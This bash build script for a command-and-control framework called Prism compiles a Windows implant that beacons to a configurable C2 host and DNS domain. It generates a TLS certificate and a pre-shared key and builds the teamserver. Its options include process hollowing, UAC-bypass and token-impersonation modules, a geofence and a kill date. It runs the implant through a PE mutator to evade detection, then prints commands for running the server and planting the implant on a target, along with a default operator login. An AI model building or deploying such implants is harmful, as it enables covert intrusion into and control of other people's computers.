#!/usr/bin/env bash
# ====================================================================
#  Prism build (macOS / Linux cross-compile via xwin) — mirrors build.bat.
#
#  Run from any directory.  Prereqs:
#    * Go 1.22+ on PATH
#    * LLVM with clang-cl + llvm-ml64 (brew install llvm) + lld-link on PATH
#    * An xwin splat (https://github.com/Jake-Andrew/xwin): <prism>/.xwin,
#      $XWIN_HOME, or ~/xwin-out.  The builder also auto-detects a
#      repo-local .xwin by walking up from its working directory.
#
#  Production build (default):
#    ./build.sh -C2Host c2.example.com -CDomain c2.example.com
#
#  Localhost test build:
#    ./build.sh -Localhost
#      -> auto-fills host=127.0.0.1, domain=c2.local, port=8443
#      -> skips geofence + kill date
#      -> prints exact run commands at the end
#
#  Other options (flag names match build.bat, case-insensitive):
#    ./build.sh -Toolchain mingw -Compiler x86_64-w64-mingw32-gcc
#    ./build.sh -XwinDir /path/to/splat
#    ./build.sh -BuildModules uac_cmstplua,token_impersonate
#    ./build.sh -Hollow dllhost
#    ./build.sh -Debug
#
#  VxLang is a Windows-only post-build PE mutator. On macOS/Linux build.sh
#  attempts it under Wine against the newest ~/Downloads/vxlang.*.full
#  (wine auto-detected: $WINE, PATH, Homebrew, ~/.prism-wine, then
#  Whisky's GPTK wine + its .NET-ready bottle). Verdict (2026-08-18):
#  vxlang does NOT run under Wine on Apple Silicon (its VM crashes);
#  build.sh ships the unprotected implant and points at the Windows box.
#  Force-skip with -SkipVxLang.
# ====================================================================
set -euo pipefail

PRISM_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
PRISM_WORK="$PRISM_DIR/build"

# ---------- argument parsing (build.bat-compatible names) -------------
C2HOST=""; C2DOMAIN=""; C2PORT=""
TOOLCHAIN=""; COMPILER=""; XWIN_DIR=""
BUILD_MODULES=""; HOLLOW=""; DEBUG=0
GEO_LOCALE=""; GEO_TZ=""; KILL_DATE=""
LOCALHOST=0
SKIP_VXLANG=0

lower() { printf '%s' "$1" | tr '[:upper:]' '[:lower:]'; }

while [[ $# -gt 0 ]]; do
    case "$(lower "$1")" in
        -c2host)        shift; C2HOST="$1"; shift ;;
        -cdomain)       shift; C2DOMAIN="$1"; shift ;;
        -c2port)        shift; C2PORT="$1"; shift ;;
        -toolchain)     shift; TOOLCHAIN="$1"; shift ;;
        -compiler)      shift; COMPILER="$1"; shift ;;
        -xwindir)       shift; XWIN_DIR="$1"; shift ;;
        -buildmodules)  shift; BUILD_MODULES="$1"; shift ;;
        -hollow)        shift; HOLLOW="$1"; shift ;;
        -geolocale)     shift; GEO_LOCALE="$1"; shift ;;
        -geotimezone)   shift; GEO_TZ="$1"; shift ;;
        -killdate)      shift; KILL_DATE="$1"; shift ;;
        -localhost)     LOCALHOST=1; shift ;;
        -debug)         DEBUG=1; shift ;;
        -skipvxlang)    SKIP_VXLANG=1; shift ;;   # force-skip VxLang step
        -vcvars|-vxlang|-gcc|-prismdir)
            echo "error: $1 is Windows-only and not supported by build.sh" >&2
            exit 1
            ;;
        *)
            echo "Unknown arg: $1" >&2
            exit 1
            ;;
    esac
done

# ---------- -Localhost: apply localhost-friendly defaults -------------
if [[ "$LOCALHOST" == "1" ]]; then
    [[ -z "$C2HOST" ]]   && C2HOST="127.0.0.1"
    [[ -z "$C2DOMAIN" ]] && C2DOMAIN="c2.local"
    [[ -z "$C2PORT" ]]   && C2PORT="8443"
    echo "=== -Localhost: using host=127.0.0.1 domain=c2.local port=8443 (no geo, no kill)"
fi
if [[ -z "$C2HOST" || -z "$C2DOMAIN" ]]; then
    echo "error: -C2Host and -CDomain are required (or use -Localhost)" >&2
    exit 1
fi

# ---------- 1. Generate a self-signed TLS cert + leaf SHA-256 pin ----
# Flat work dir <prism>/build/, wiped before each build like build.bat.
rm -rf "$PRISM_WORK"
mkdir -p "$PRISM_WORK"
echo "=== [1/4] Generating self-signed TLS cert ==="
(
    cd "$PRISM_DIR/teamserver"
    go run ./cmd/prism-tlsgen -cn "$C2HOST" -out "$PRISM_WORK/tls"
)
CERT="tls/server.crt"

# ---------- 2. Build the Go binaries (builder, server, evm, tlsgen) --
echo "=== [2/4] Building Go binaries ==="
(
    cd "$PRISM_DIR/teamserver"
    go build -o "$PRISM_WORK/prism-server" -ldflags="-s -w" ./cmd/prism-server
    go build -o "$PRISM_WORK/prism-evm"     -ldflags="-s -w" ./cmd/prism-evm
    go build -o "$PRISM_WORK/prism-tlsgen"  -ldflags="-s -w" ./cmd/prism-tlsgen
)
(
    cd "$PRISM_DIR/builder"
    go build -o "$PRISM_WORK/prism-build" .
)

# ---------- 3. Build the C implant (via the Go builder) --------------
echo "=== [3/4] Building implant ==="
BUILDER_ARGS=(
    --host "$C2HOST" --dns-domain "$C2DOMAIN"
    --tls-cert "$PRISM_WORK/$CERT"
    --implant-dir "$PRISM_DIR/implant" --modules-dir "$PRISM_DIR/modules"
    --out "$PRISM_WORK/implant.exe"
    --print-psk "$PRISM_WORK/.psk.hex"
)
[[ -n "$C2PORT" ]]     && BUILDER_ARGS+=( --port "$C2PORT" )
[[ -n "$KILL_DATE" ]]  && BUILDER_ARGS+=( --kill-date "$KILL_DATE" )
[[ -n "$GEO_LOCALE" ]] && BUILDER_ARGS+=( --geo-locale "$GEO_LOCALE" )
[[ -n "$GEO_TZ" ]]     && BUILDER_ARGS+=( --geo-timezone "$GEO_TZ" )
[[ -n "$HOLLOW" ]]     && BUILDER_ARGS+=( --hollow "$HOLLOW" )
[[ "$DEBUG" == "1" ]]  && BUILDER_ARGS+=( --debug )

# Default toolchain: xwin on non-Windows hosts. The builder auto-detects
# clang-cl and the splat; pass --xwin-dir explicitly when a repo-local
# .xwin exists so the build never depends on the CWD.
[[ -z "$TOOLCHAIN" ]]  && TOOLCHAIN="xwin"
BUILDER_ARGS+=( --toolchain "$TOOLCHAIN" )
if [[ -n "$COMPILER" ]]; then
    BUILDER_ARGS+=( --compiler "$COMPILER" )
fi
if [[ -z "$XWIN_DIR" && -d "$PRISM_DIR/.xwin" ]]; then
    XWIN_DIR="$PRISM_DIR/.xwin"
fi
if [[ -n "$XWIN_DIR" ]]; then
    BUILDER_ARGS+=( --xwin-dir "$XWIN_DIR" )
fi

if [[ "$(lower "$BUILD_MODULES")" == "none" ]]; then
    echo "=== Skipping module DLL build (-BuildModules none)"
else
    [[ -z "$BUILD_MODULES" ]] && BUILD_MODULES="all"
    BUILDER_ARGS+=( --build-modules "$BUILD_MODULES" --module-out-dir "$PRISM_WORK/modules" )
fi

"$PRISM_WORK/prism-build" "${BUILDER_ARGS[@]}"

PSKHEX=""
if [[ -f "$PRISM_WORK/.psk.hex" ]]; then
    PSKHEX="$(tr -d '[:space:]' < "$PRISM_WORK/.psk.hex")"
fi

# ---------- 4. (Optional) VxLang protection via Wine ------------------
# VxLang is a Windows-only post-build PE mutator. On macOS/Linux it runs
# under Wine when both are available; otherwise it's skipped (same as
# build.bat when VxLang isn't found).
IMPLANT_OUT="$PRISM_WORK/implant.exe"
VXLANG_OK=0
VXLANG_DIR=""  # -VxLang <dir> or auto-detected newest ~/Downloads/vxlang.*.full

# Wine resolution: $WINE > PATH (verified working wine64/wine) >
# /opt/homebrew/bin/wine (Homebrew wine@staging/stable) >
# ~/.prism-wine (dedicated copy of Yaagl's wine tree).
PRISM_WINE="${WINE:-}"
if [[ -z "$PRISM_WINE" ]]; then
    for c in wine64 wine; do
        if command -v "$c" >/dev/null 2>&1 && "$c" --version >/dev/null 2>&1; then
            PRISM_WINE="$(command -v "$c")"
            break
        fi
    done
fi
if [[ -z "$PRISM_WINE" && -x /opt/homebrew/bin/wine ]] && /opt/homebrew/bin/wine --version >/dev/null 2>&1; then
    PRISM_WINE=/opt/homebrew/bin/wine
fi
if [[ -z "$PRISM_WINE" && -x "$HOME/.prism-wine/bin/wine64" ]]; then
    PRISM_WINE="$HOME/.prism-wine/bin/wine64"
fi
# Whisky (GPTK wine 11) — the only wine on Apple Silicon that hosts the
# .NET Framework CLR (verified: NGen runs, CLRCreateInstance succeeds).
if [[ -z "$PRISM_WINE" && -x "$HOME/Library/Application Support/com.franke.Whisky/Libraries/Wine/bin/wine64" ]]; then
    PRISM_WINE="$HOME/Library/Application Support/com.franke.Whisky/Libraries/Wine/bin/wine64"
fi

# Wine prefix for VxLang (wine-version-bound; recreate + reinstall .NET
# Framework 4.8 when the wine binary changes). When we're on Whisky's
# wine, prefer the newest Whisky bottle that already has the CLR
# (mscoreei.dll in system32) — install .NET there once via Whisky's
# winetricks, and build.sh picks it up automatically.
PRISM_WINE_PREFIX="${PRISM_WINE_PREFIX:-$HOME/.cache/prism-vxlang}"
if [[ "$PRISM_WINE_PREFIX" == "$HOME/.cache/prism-vxlang" ]]; then
    for bottle in $(find "$HOME/Library/Containers/com.franke.Whisky/Bottles" -maxdepth 2 -name system.reg 2>/dev/null | sort); do
        bd="$(dirname "$bottle")"
        if [[ -f "$bd/drive_c/windows/system32/mscoreei.dll" ]]; then
            PRISM_WINE_PREFIX="$bd"
            break
        fi
    done
fi

# VxLang resolution: -VxLang <dir> > $VXLANG_DIR > newest ~/Downloads/vxlang.*.full
if [[ -z "$VXLANG_DIR" ]]; then
    VXLANG_DIR="$(ls -d "$HOME"/Downloads/vxlang.*.full 2>/dev/null | sort | tail -1)"
fi
if [[ -n "$VXLANG_DIR" && ! -f "$VXLANG_DIR/vxlang.exe" ]]; then
    # Archives extract to <name>/<name>/ — unwrap a single nested dir.
    nested="$(find "$VXLANG_DIR" -maxdepth 2 -name vxlang.exe -type f 2>/dev/null | head -1)"
    [[ -n "$nested" ]] && VXLANG_DIR="$(dirname "$nested")"
fi

if [[ -z "$PRISM_WINE" ]]; then
    echo "=== [4/4] VxLang protection: skipped (no working wine; set \$WINE or copy wine to ~/.prism-wine) ==="
elif [[ "$SKIP_VXLANG" == "1" ]]; then
    echo "=== [4/4] VxLang protection: skipped (-SkipVxLang) ==="
elif [[ -z "$VXLANG_DIR" || ! -f "$VXLANG_DIR/vxlang.exe" ]]; then
    echo "=== [4/4] VxLang protection: skipped (vxlang.exe not found; set -VxLang <dir> or drop it in ~/Downloads) ==="
else
    echo "=== [4/4] Applying VxLang protection ($("$PRISM_WINE" --version 2>/dev/null | head -1), $(basename "$VXLANG_DIR")) ==="

    # VxLang 2.4.x hosts the .NET CLR; the prefix needs .NET Framework 4.8.
    # Detect the mscoreei.dll bootstrap shim (installed once per prefix by:
    #   wine wineboot -i && wine ~/Downloads/ndp48-x86-x64-allos-enu.exe /q /norestart
    # under WINEPREFIX=$PRISM_WINE_PREFIX). A wine-version change
    # means recreating the prefix (rm -rf "$PRISM_WINE_PREFIX").
    PREFIX_WIN="$PRISM_WINE_PREFIX/drive_c/windows"
    if [[ ! -f "$PREFIX_WIN/system32/mscoreei.dll" ]]; then
        echo "    [!] .NET Framework 4.8 not installed in the wine prefix;"
        echo "        VxLang 2.4.x will exit silently. Install once with:"
        echo "        WINEPREFIX=$PRISM_WINE_PREFIX WINEDEBUG=-all \"$PRISM_WINE\" wineboot -i"
        echo "        WINEPREFIX=$PRISM_WINE_PREFIX WINEDEBUG=-all \"$PRISM_WINE\" $HOME/Downloads/ndp48-x86-x64-allos-enu.exe /q /norestart"
    fi

    # License: vxlang.vxm must sit next to vxlang.exe. Stage the newest
    # ~/Downloads/vxlang*.vxm if the distro doesn't ship one.
    if [[ ! -f "$VXLANG_DIR/vxlang.vxm" ]]; then
        lic="$(ls -t "$HOME"/Downloads/vxlang*.vxm 2>/dev/null | head -1)"
        if [[ -n "$lic" ]]; then
            cp -f "$lic" "$VXLANG_DIR/vxlang.vxm"
            echo "    staged license: $lic -> $VXLANG_DIR/vxlang.vxm"
        else
            echo "    no vxlang.vxm license found; VxLang will refuse to run"
        fi
    fi

    # Rewrite implant/vxlang.json for the work dir: bare filenames (run
    # from build/), and allow-wine-system so the tool runs under Wine.
    # The committed implant/vxlang.json stays untouched (Windows-canonical).
    sed -e 's|\.\./implant\.protected\.exe|implant.protected.exe|' \
        -e 's|\.\./implant\.exe|implant.exe|' \
        -e 's|"allow-wine-system": *false|"allow-wine-system": true|' \
        "$PRISM_DIR/implant/vxlang.json" > "$PRISM_WORK/vxlang.json"

    # 2.4.x uses --opt-project <json>; 2.3.x takes the config positionally.
    # Try --opt-project first, fall back to positional.
    if ! (
        cd "$PRISM_WORK"
        WINEPREFIX="$PRISM_WINE_PREFIX" WINEDEBUG=-all \
            "$PRISM_WINE" "$VXLANG_DIR/vxlang.exe" --opt-project vxlang.json >/dev/null 2>&1
        [[ -f implant.protected.exe ]]
    ); then
        (
            cd "$PRISM_WORK"
            WINEPREFIX="$PRISM_WINE_PREFIX" WINEDEBUG=-all \
                "$PRISM_WINE" "$VXLANG_DIR/vxlang.exe" vxlang.json >/dev/null 2>&1
        )
    fi

    if [[ -f "$PRISM_WORK/implant.protected.exe" ]]; then
        mv -f "$PRISM_WORK/implant.protected.exe" "$PRISM_WORK/implant.vxlang.exe"
        IMPLANT_OUT="$PRISM_WORK/implant.vxlang.exe"
        VXLANG_OK=1
        echo "    [+] implant.vxlang.exe ($(stat -f%z "$IMPLANT_OUT" 2>/dev/null) bytes)"
    else
        echo "    [!] VxLang produced no output — on Apple Silicon this is expected:"
        echo "        its virtualized core crashes under Wine (see AGENTS.md)."
        echo "        Apply VxLang on the Windows box (build.bat) instead; shipping unprotected implant.exe."
    fi
fi

# ---------- Summary + run commands -------------------------------------
echo
echo "============================================================"
echo "  Build complete"
echo "============================================================"
echo "  Implant:  $IMPLANT_OUT"
if [[ "$VXLANG_OK" == "1" ]]; then
    echo "  (unprotected: $PRISM_WORK/implant.exe)"
fi
echo "  Cert:     $PRISM_WORK/$CERT"
echo "  Workdir:  $PRISM_WORK"
echo
echo "  PSK:      $PSKHEX"
echo

if [[ "$LOCALHOST" == "1" ]]; then
    # Single TLS listener serves both the operator UI and the implant's
    # encrypted /api/v1/* beacons. --dns 53530 sidesteps the macOS
    # mDNS reservation on 5353, same as on Windows.
    SERVER_API="127.0.0.1:$C2PORT"
    SERVER_DNS="127.0.0.1:53530"
    echo "  ----- Localhost test - run these in two terminals -----"
    echo
    echo "  Terminal 1 (teamserver):"
    echo "    \"$PRISM_WORK/prism-server\" --api $SERVER_API --dns $SERVER_DNS --domain $C2DOMAIN --psk $PSKHEX --cert $PRISM_WORK/tls/server.crt --key $PRISM_WORK/tls/server.key"
    echo
    echo "  Terminal 2 (implant):"
    echo "    copy $IMPLANT_OUT to the Windows target and run it"
    echo
    echo "  Open the operator UI at:"
    echo "    https://127.0.0.1:$C2PORT/   (UI + implant beacons on the same port)"
    echo "  login: operator / prism   (auto-created only if no operators exist)"
    echo
else
    echo "  Run the teamserver with:"
    echo "    \"$PRISM_WORK/prism-server\" --api :8443 --dns :53530 --domain $C2DOMAIN --psk $PSKHEX --cert $PRISM_WORK/tls/server.crt --key $PRISM_WORK/tls/server.key"
    echo
    echo "  Then copy $IMPLANT_OUT to the target and run it."
fi
